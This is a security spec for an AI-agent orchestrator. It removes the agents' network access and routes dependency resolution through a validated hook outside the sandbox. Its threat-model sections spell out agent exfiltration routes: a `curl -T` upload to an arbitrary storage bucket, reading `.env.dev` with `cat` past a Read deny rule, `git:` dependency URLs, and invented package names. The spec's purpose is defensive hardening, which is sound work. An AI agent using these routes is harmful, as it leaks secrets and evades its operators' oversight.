---
tags:
  - spec
  - orchestrator-v4
topic: orchestrator_v4
area: security
priority: P0
depends_on: []
---
# 03. Agents get no network; the orchestrator resolves dependencies

Read `README.md` in this folder first, then `docs/workflow/workflow_enforcement.md`.

## What

- Remove every allowed network host from the agent sandbox.
- When an agent edits a `pubspec.yaml`, a hook asks the orchestrator's own code to validate
  the change and run `flutter pub get` outside the sandbox.
- Validate pubspec changes before **any** unsandboxed `pub get`, including the one the
  orchestrator already runs before gates.

## Why

- Agents may reach `pub.dev` and `storage.googleapis.com` (`agentSettings`, `allowedDomains`).
  The second is a general object store: `curl -T file https://storage.googleapis.com/<any
  bucket>/…` uploads anything the agent can read, and since W51 that includes the real
  `.env.dev` (a `Read` deny rule does not stop `cat`).
- The only reason agents need a network is `pub get` after a step's `pubspec.yaml` bullets.
- `ChainRun._pubGet` already runs `flutter pub get` unsandboxed on whatever pubspecs the agent
  left. A `git:` dependency makes pub clone an arbitrary URL from outside the sandbox: an
  exfiltration channel (data in the URL) that exists today.

## Probe first

Before building, verify with a scripted `claude -p` on Haiku, as the earlier findings were:

1. With `network.allowedDomains: []` and `strictAllowlist: true`, the sandbox starts and
   `curl https://pub.dev` fails inside Bash.
2. A `PostToolUse` hook runs outside the Bash sandbox and can reach the network.
3. With the package config already resolved, `dart analyze`, `agentctl t <file>` and
   `agentctl gen <package>` all work offline.

If 1 or 2 is false, stop and report; do not keep a host "temporarily".

## How it works

### `agentctl deps`

New command in `lib/agentctl.dart` and `lib/src/commands/deps.dart`:

1. `pubspecProblems(ws, base: 'HEAD')`: for every `pubspec.yaml` under `packages/` and `apps/`
   that differs from `HEAD`, parse both versions and report any entry under `dependencies`,
   `dev_dependencies` or `dependency_overrides` that is new or changed and is not one of:
   - a plain version constraint string (`^1.2.3`, `any`, `">=1.0.0 <2.0.0"`);
   - `{sdk: flutter}` / `{sdk: dart}`;
   - `{workspace: true}` or a `path:` that resolves inside the worktree's `packages/` or
     `apps/`.

   `git:`, `hosted:` with a `url`, and any other `path:` are problems. So is a change to the
   root `pubspec.yaml` or a new `dependency_overrides` section.
2. No problems: run `flutter pub get` at the root, then `markResolved` and `seedNativeAssets`
   (move both, with `dependenciesStale`, from `run_chain.dart` into `deps.dart`).
3. Print one JSON verdict like every gate: `ok`, `summary`, and `problems` or the last 15 lines
   of pub's output.

`ChainRun.resolveDependencies` calls the same function, so a bad pubspec halts
(`Halt(key, 'a pubspec declares a dependency source agents may not add', …)`) instead of being
fetched.

### The hook

`post_edit.sh`: when the edited file matches `packages/*/pubspec.yaml` or
`apps/*/pubspec.yaml`, run `"$AGENT_BIN" deps` **directly** (not through `run.sh`: it needs the
network) with `PATH="$AGENT_SDK/bin:/usr/bin:/bin"`, and return its summary as
`additionalContext`:

- ok: `Dependencies resolved.`
- problems: `Dependency not allowed: <entry>. Only pub.dev version constraints and workspace
  packages may be added.`
- pub failure: the tail.

Raise that hook's `timeout` in `agentSettings` to 300.

### The sandbox

- `agentSettings`: `'allowedDomains': <String>[]`.
- `pre_bash.sh`: block `pub get`, `pub add`, `pub upgrade`, `pub downgrade`
  (`flutter` or `dart`) for every role with: `dependencies resolve by themselves when you save
  a pubspec.yaml`.
- `groundRules` in `briefs.dart`: replace "Network reaches pub.dev only" with "There is no
  network. Editing a `pubspec.yaml` resolves dependencies for you."
- `ClaudeCli.agentEnv`: add `FLUTTER_SUPPRESS_ANALYTICS=true`, `DO_NOT_TRACK=1`, `CI=true` is
  **not** added (it changes golden behaviour). Agents reported the Flutter tool trying to reach
  `google-analytics.com`.

## Tests

- New `deps_test.dart`:
  - a version bump and a new `^` constraint pass;
  - `git:`, `hosted: {url: …}`, `path: ../../outside`, a root pubspec change and a new
    `dependency_overrides` each produce a problem naming the entry;
  - `{workspace: true}`, `{sdk: flutter}` and `path: ../core` pass;
  - with problems, no `flutter pub get` is recorded by `_recording_shell.dart`.
- `orchestrator_units_test.dart`: `agentSettings` has an empty `allowedDomains`.
- `run_chain_test.dart`: a fake agent that adds a `git:` dependency halts before any gate runs.
- Hook test (bash, driven from a Dart test with a fake `AGENT_BIN`): editing a pubspec calls
  `deps`; editing a `.dart` file does not.

## Acceptance

- The three probes are recorded as a finding.
- A real `claude -p` agent launched with the generated settings cannot `curl` any host, and
  after editing a package `pubspec.yaml` to add `collection: ^1.19.0` can import it in a test
  run with `agentctl t`.

## Do

- Keep `pub get` the only thing that runs outside the sandbox on agent input, and keep the
  validation in front of it in one function.
- Treat an unparsable pubspec as a problem, not as "no dependencies".
- Update rule 1 of `workflow_enforcement.md`, the baseline JSON in
  `workflow_sandbox_findings.md` and "Rules every agent runs under" in
  `docs/guides/planning.md`.

## Don't

- Don't allow a host "just for the probe" in the generated settings.
- Don't run `build_runner`, tests or any package code from the hook: only `pub get`.
- Don't accept a `path:` by string prefix; resolve it and compare canonical paths.
- Don't change the gate sandbox here (it is already offline).

## Residual risk (accepted)

`pub get` still asks pub.dev for the package names a pubspec lists, so a hostile agent can leak
a few bytes per request through invented package names. Closing that needs an offline mirror.
